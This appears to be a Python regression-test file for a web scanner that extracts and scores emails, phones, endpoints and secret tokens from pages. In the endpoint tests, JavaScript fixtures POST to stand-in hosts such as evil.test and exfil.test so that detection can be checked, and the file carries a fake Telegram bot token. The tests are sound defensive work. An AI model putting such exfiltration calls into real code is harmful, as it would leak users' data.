"""Regression tests built from a real scan of a benign web app (scan #11) that produced many false positives."""
import re
import tempfile
import unittest
from pathlib import Path

from bs4 import BeautifulSoup

from tests import _setup  # noqa: F401
from snakeeyes.artifact_extractor import ArtifactExtractor, ExtractionContext, detect_vendor, endpoint_keyword
from snakeeyes.enrichment import EnrichmentEngine
from snakeeyes.models import Artifact, ScanConfig, T
from snakeeyes.pipeline import ScanPipeline
from snakeeyes.prioritizer import PrioritizationAlgorithm
from snakeeyes.report_generator import ReportGenerator
from snakeeyes.storage import Storage
from snakeeyes.utils import make_evidence, mid_short

TOKEN = "7312345678:AAFk3Lq9ZxW2mN8vB5cR7tYu1iOp6aSdF0g"
EMAILS = [f"dev{i}@gmail.com" for i in range(12)] + ["12345+someone@users.noreply.github.com", "me@lmb.io"]


def vendor_bundle(extra=""):
    authors = "\n".join(f" * @author Person {i} <{e}>" for i, e in enumerate(EMAILS))
    return (f"/*! peerjs v1.5 | MIT License | https://opencollective.com/peer\n{authors}\n */\n"
            f'!function(){{var r=(a>>>0)+16777216;var d="https://opencollective.com/peer";{extra}}}();\n'
            "//# sourceMappingURL=peer.min.js.map")


def ex():
    return ArtifactExtractor("example.com", lambda h: h.endswith("example.com"))


def run_js(content, url="https://example.com/assets/app.js"):
    ctx = ExtractionContext(url=url, content=content, kind="js", component="js_file")
    arts = ex().extract(ctx)
    pr = PrioritizationAlgorithm("example.com", {"example.com"})
    for a in arts:
        pr.apply(a)
    return ctx, arts


def of(arts, t):
    return [a for a in arts if a.type == t]


class VendorLibraryTests(unittest.TestCase):
    def test_bundle_is_recognised_as_vendor(self):
        ok, signals = detect_vendor("https://example.com/assets/peerjs.min.js", vendor_bundle())
        self.assertTrue(ok)
        self.assertIn("licence / copyright banner", signals)

    def test_site_own_code_is_not_vendor(self):
        ok, _ = detect_vendor("https://example.com/assets/app.js", 'fetch("/api/send.php");')
        self.assertFalse(ok)

    def test_identity_and_endpoints_suppressed_in_vendor_file(self):
        ctx, arts = run_js(vendor_bundle(), "https://example.com/assets/vendor/peerjs.min.js")
        self.assertTrue(ctx.vendor)
        for t in (T.EMAIL, T.PHONE, T.JS_ENDPOINT, T.USERNAME):
            self.assertEqual(of(arts, t), [], t)

    def test_secrets_are_still_reported_from_vendor_files(self):
        _, arts = run_js(vendor_bundle(f'var t="{TOKEN}";'), "https://example.com/assets/vendor/peerjs.min.js")
        self.assertEqual([a.value for a in of(arts, T.TELEGRAM)], [TOKEN])


class BulkAndCommentTests(unittest.TestCase):
    def test_many_emails_in_one_file_are_low(self):
        body = "\n".join(f"// contributor: {e}" for e in EMAILS) + "\nvar x = 1;"
        _, arts = run_js(body)
        emails = of(arts, T.EMAIL)
        self.assertEqual(len(emails), len(EMAILS))
        for a in emails:
            self.assertEqual(a.component, "js_comment")
            self.assertEqual(a.label, "low", f"{a.value} scored {a.score}: {a.reasons}")

    def test_single_author_email_in_comment_is_not_promoted(self):
        _, arts = run_js("// coded by solo.dev@gmail.com\nvar x = 1;")
        a = of(arts, T.EMAIL)[0]
        self.assertLess(a.score, 40)       # visible to the analyst, but not enriched as 'medium'

    def test_email_in_real_code_still_scores_medium(self):
        _, arts = run_js('var to = "owner.kit@gmail.com"; send(to);')
        self.assertGreaterEqual(of(arts, T.EMAIL)[0].score, 40)

    def test_structural_html_comments_are_skipped(self):
        html = "<html><!-- Map Engine --><!-- BOTTOM NAVIGATION --><!-- admin panel: password in config.php --></html>"
        ctx = ExtractionContext(url="https://example.com/", content=html, kind="html", soup=BeautifulSoup(html, "html.parser"))
        comments = [a.value for a in of(ex().extract(ctx), T.COMMENT)]
        self.assertEqual(comments, ["admin panel: password in config.php"])

    def test_plain_comment_gets_no_source_bonus(self):
        a = Artifact(T.COMMENT, "A fairly long descriptive comment about layout", "https://example.com/", "html_comment", "dom_comment", "x")
        PrioritizationAlgorithm("example.com").apply(a)
        self.assertEqual(a.score, 8)


class PhoneTests(unittest.TestCase):
    def test_numeric_constant_is_not_a_phone(self):
        _, arts = run_js('var x=(a>>>0)+16777216; var s=" Call +16777216 now";')
        self.assertEqual(of(arts, T.PHONE), [])

    def test_quoted_phone_in_script_is_kept(self):
        _, arts = run_js('var wa = "+62 813-7788-4421";')
        self.assertEqual([a.value for a in of(arts, T.PHONE)], ["+6281377884421"])

    def test_phone_inside_html_attribute_is_ignored(self):
        html = '<div data-ref="0813 7788 4421" style="width:1px">x</div>'
        ctx = ExtractionContext(url="https://example.com/", content=html, kind="html", soup=BeautifulSoup(html, "html.parser"))
        self.assertEqual(of(ex().extract(ctx), T.PHONE), [])


class EndpointTests(unittest.TestCase):
    def test_keyword_is_matched_on_path_tokens_only(self):
        self.assertFalse(endpoint_keyword("https://opencollective.com/peer"))      # 'collect' inside the host
        self.assertFalse(endpoint_keyword("https://x.test/catalog/blogpost"))      # 'log' / 'post' inside words
        self.assertTrue(endpoint_keyword("https://x.test/api/collect"))

    def test_documentation_urls_are_low_but_real_calls_are_high(self):
        js = ('var d="https://opencollective.com/peer";\n'
              'var a="https://appleid.cdn-apple.com/appleauth/static/jsapi/appleid/1/en_US/appleid.auth.js";\n'
              'fetch("https://evil.test/post.php",{method:"POST"});\n'
              'var u="https://exfil.test/collect/send.php";')
        _, arts = run_js(js)
        by = {a.value: a for a in of(arts, T.JS_ENDPOINT)}
        self.assertEqual(by["https://opencollective.com/peer"].label, "low")
        self.assertNotIn("https://appleid.cdn-apple.com/appleauth/static/jsapi/appleid/1/en_US/appleid.auth.js", by)
        self.assertGreaterEqual(by["https://evil.test/post.php"].score, 60)
        self.assertGreaterEqual(by["https://exfil.test/collect/send.php"].score, 60)

    def test_urls_in_comments_are_ignored(self):
        _, arts = run_js('// see https://evil.test/api/collect for docs\nvar x=1;')
        self.assertEqual(of(arts, T.JS_ENDPOINT), [])


class EvidenceTests(unittest.TestCase):
    def test_locator_and_highlight_point_at_the_match(self):
        text = 'a\nb\nvar m = "Owner@Evil.test";\nz\n'
        _, arts = run_js(text)
        a = of(arts, T.EMAIL)[0]
        self.assertTrue(a.locator.startswith("line 3, col 10"), a.locator)
        self.assertEqual(a.snippet[a.hl[0]:a.hl[1]].lower(), a.value)

    def test_minified_files_get_a_bounded_window_and_flag(self):
        text = "x" * 900 + ' var m="a@evil.test"; ' + "y" * 900
        _, arts = run_js(text)
        a = of(arts, T.EMAIL)[0]
        self.assertIn("minified", a.locator)
        self.assertLess(len(a.snippet), 700)
        self.assertEqual(a.snippet[a.hl[0]:a.hl[1]], "a@evil.test")

    def test_make_evidence_and_mid_short(self):
        snip, loc, hl = make_evidence("one\ntwo target three\nfour", 8, 14)
        self.assertEqual(snip[hl[0]:hl[1]], "target")
        self.assertTrue(loc.startswith("line 2"))
        s = mid_short("https://very-long-host-name.example/path/to/assets/peerjs.min.js", 40)
        self.assertTrue(s.endswith("peerjs.min.js") and s.startswith("https://") and len(s) <= 41)


class EnrichmentLimitTests(unittest.TestCase):
    def test_per_type_cap_and_bulk_skip(self):
        st = Storage(Path(tempfile.mkdtemp()) / "e.db")
        pr = PrioritizationAlgorithm("example.com")
        for i in range(15):
            a = Artifact(T.EMAIL, f"p{i}@gmail.com", "https://example.com/", "mailto_link", "m", "s", page_contexts=["credential"])
            st.save_artifact(1, pr.apply(a))
        bulk = Artifact(T.EMAIL, "bulk@gmail.com", "https://example.com/", "mailto_link", "m", "s", page_contexts=["credential"], meta={"bulk": 40})
        st.save_artifact(1, pr.apply(bulk))
        cfg = ScanConfig(max_enrich_per_type=10)
        eng = EnrichmentEngine(st, 1, cfg, pr, lambda *a, **k: None)
        chosen = eng.artifact_selection(1)
        self.assertEqual(len(chosen), 10)
        self.assertNotIn("bulk@gmail.com", {a["value"] for a in chosen})
        self.assertEqual(eng.stats["skipped_cap"], 5)


class ReportTests(unittest.TestCase):
    def test_pdf_embeds_a_unicode_font_and_survives_special_characters(self):
        st = Storage(Path(tempfile.mkdtemp()) / "r.db")
        sid = st.create_scan("https://example.com", "https://example.com/", ScanConfig(url="https://example.com"))
        pr = PrioritizationAlgorithm("example.com")
        a = Artifact(T.METADATA, "credit: Medellín — Local Map … §8.2", "https://example.com/" + "a" * 120 + "/file.js",
                     "html_body", "regex_credit", "Developed by Medellín — Local Map … §8.2", meta={"kind": "credit"},
                     locator="line 4, col 2", hl=(12, 20))
        st.save_artifact(sid, pr.apply(a))
        out = Path(tempfile.mkdtemp()) / "r.pdf"
        ReportGenerator(st, sid).export_pdf(out)
        data = out.read_bytes()
        self.assertEqual(data[:4], b"%PDF")
        self.assertIn(b"DejaVuSans", data)


class MigrationTests(unittest.TestCase):
    def test_database_from_v1_0_gains_new_columns(self):
        import sqlite3
        db = Path(tempfile.mkdtemp()) / "old.db"
        c = sqlite3.connect(db)
        c.executescript("CREATE TABLE artifacts(id INTEGER PRIMARY KEY, scan_id INTEGER, artifact_id TEXT, type TEXT, value TEXT,"
                        " source_url TEXT, component TEXT, method TEXT, snippet TEXT, timestamp TEXT, evidence_hash TEXT, potential INTEGER,"
                        " origin TEXT, meta_json TEXT, page_contexts_json TEXT, score INTEGER, label TEXT, reasons_json TEXT,"
                        " enriched INTEGER DEFAULT 0, sightings INTEGER DEFAULT 1);"
                        "CREATE TABLE sightings(id INTEGER PRIMARY KEY, scan_id INTEGER, artifact_pk INTEGER, source_url TEXT, component TEXT,"
                        " method TEXT, snippet TEXT, timestamp TEXT, evidence_hash TEXT);")
        c.commit()
        c.close()
        st = Storage(db)
        cols = {r["name"] for r in st.conn.execute("PRAGMA table_info(artifacts)")}
        self.assertTrue({"locator", "hl_start", "hl_end"} <= cols)


class VendorPipelineTest(unittest.TestCase):
    """End-to-end: a page that loads a bundled third-party library must not produce contributor e-mails."""

    def test_scan_of_page_with_vendor_bundle(self):
        from eval.sim_site.server import start_server
        root = Path(tempfile.mkdtemp())
        (root / "assets" / "vendor").mkdir(parents=True)
        (root / "index.html").write_text('<html><head><title>Map</title></head><body><p>Local map app</p>'
                                         '<script src="/assets/vendor/peerjs.min.js"></script></body></html>', encoding="utf-8")
        (root / "assets" / "vendor" / "peerjs.min.js").write_text(vendor_bundle(), encoding="utf-8")
        srv = start_server(root, 8096)
        try:
            st = Storage(Path(tempfile.mkdtemp()) / "p.db")
            cfg = ScanConfig(url="http://127.0.0.1:8096/", allow_private=True, rate_limit=0, browser_mode="never", enrich=False)
            sid = ScanPipeline(st, cfg).run()
            arts = st.list_artifacts(sid)
            self.assertEqual([a for a in arts if a["type"] in ("email", "phone", "js_endpoint")], [])
            notes = st.get_scan(sid)["summary"]["notes"]
            self.assertTrue(any("third-party library" in n for n in notes), notes)
            self.assertEqual([a for a in arts if a["label"] in ("high", "medium-high")], [])
        finally:
            srv.shutdown()
            srv.server_close()


if __name__ == "__main__":
    unittest.main()
